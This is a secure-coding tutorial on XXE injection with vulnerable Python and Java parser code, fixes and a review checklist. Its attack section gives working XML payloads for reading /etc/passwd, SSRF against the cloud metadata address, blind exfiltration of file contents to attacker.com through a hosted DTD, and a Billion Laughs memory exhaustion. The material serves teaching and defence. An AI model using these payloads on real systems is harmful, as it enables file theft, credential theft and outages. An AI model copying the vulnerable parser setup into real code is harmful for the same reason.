# 5. XML EXTERNAL ENTITY INJECTION (XXE)

**OWASP Category:** A05:2021 — Security Misconfiguration
**PortSwigger Lab:** XXE Injection
**CWE:** CWE-611

---

## The Vulnerable Code

```python
# VULNERABLE — XML parsing with external entities enabled
# views.py

from lxml import etree
from django.http import JsonResponse

def parse_stock_check(request):
    # User submits XML in request body
    xml_data = request.body

    # Problem: lxml resolves external entities by default
    parser = etree.XMLParser()
    tree = etree.fromstring(xml_data, parser)

    product_id = tree.find('productId').text
    store_id = tree.find('storeId').text

    return JsonResponse({
        'product': product_id,
        'store': store_id
    })
```

```java
// VULNERABLE — Java DocumentBuilder default settings
import javax.xml.parsers.*;
import org.w3c.dom.*;

public class StockChecker {
    public String checkStock(String xmlInput) throws Exception {
        DocumentBuilderFactory factory =
            DocumentBuilderFactory.newInstance();

        // Default: External entities ARE processed
        DocumentBuilder builder = factory.newDocumentBuilder();

        Document doc = builder.parse(
            new InputSource(new StringReader(xmlInput))
        );

        return doc.getElementsByTagName("productId")
                  .item(0).getTextContent();
    }
}
```

**What an attacker does:**

```xml
<!-- 1. Read local files -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
<!-- Server returns contents of /etc/passwd in productId field -->

<!-- 2. SSRF via XXE -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>

<!-- 3. Blind XXE — Exfiltrate data out-of-band -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<stockCheck><productId>&send;</productId><storeId>1</storeId></stockCheck>

<!-- evil.dtd on attacker server: -->
<!-- <!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.com/?data=%file;'>"> -->
<!-- %all; -->

<!-- 4. Denial of service — Billion Laughs -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!-- Exponential expansion — crashes parser with memory exhaustion -->
]>
<stockCheck><productId>&lol3;</productId><storeId>1</storeId></stockCheck>
```

---

## Fix — Disable External Entity Processing

```python
# FIXED — Python lxml with entities disabled

from lxml import etree

def parse_stock_check(request):
    xml_data = request.body

    # Disable ALL external entity processing
    parser = etree.XMLParser(
        resolve_entities=False,  # Don't resolve entities
        no_network=True,         # Don't fetch external resources
        dtd_validation=False,    # Don't load DTDs
        load_dtd=False           # Don't load external DTDs
    )

    tree = etree.fromstring(xml_data, parser)

    product_id = tree.find('productId').text
    store_id = tree.find('storeId').text

    return JsonResponse({
        'product': product_id,
        'store': store_id
    })
```

```java
// FIXED — Java with all external features disabled

DocumentBuilderFactory factory =
    DocumentBuilderFactory.newInstance();

// Disable external entities
factory.setFeature(
    "http://apache.org/xml/features/disallow-doctype-decl",
    true  // Disallow DOCTYPE entirely — strongest option
);

// If you must allow DOCTYPE, disable specific features:
factory.setFeature(
    "http://xml.org/sax/features/external-general-entities",
    false
);
factory.setFeature(
    "http://xml.org/sax/features/external-parameter-entities",
    false
);
factory.setFeature(
    "http://apache.org/xml/features/nonvalidating/load-external-dtd",
    false
);
factory.setXIncludeAware(false);
factory.setExpandEntityReferences(false);

DocumentBuilder builder = factory.newDocumentBuilder();
```

```python
# BEST PRACTICE — Use JSON instead of XML when possible
# If API accepts XML, consider migrating to JSON

# If XML is required, use defusedxml library
import defusedxml.ElementTree as ET

def parse_stock_check(request):
    # defusedxml blocks all XXE vectors by default
    tree = ET.fromstring(request.body)
    product_id = tree.find('productId').text
    return JsonResponse({'product': product_id})
```

**Source Code Review Checklist for XXE:**

```
☐ Search for XML parsers: etree, ElementTree, DocumentBuilder,
  SAXParser, XMLReader, XPathExpression
☐ Check if external entity processing is explicitly disabled
☐ Search for resolve_entities, setFeature, setExpandEntityReferences
☐ Check if DOCTYPE declarations are disallowed
☐ Look for XML upload endpoints (SOAP, SVG, DOCX, XLSX)
☐ Check for XSLT processing — also vulnerable to XXE
☐ Verify defusedxml or similar safe library is used
☐ Check if Content-Type: text/xml is accepted on any endpoint
```
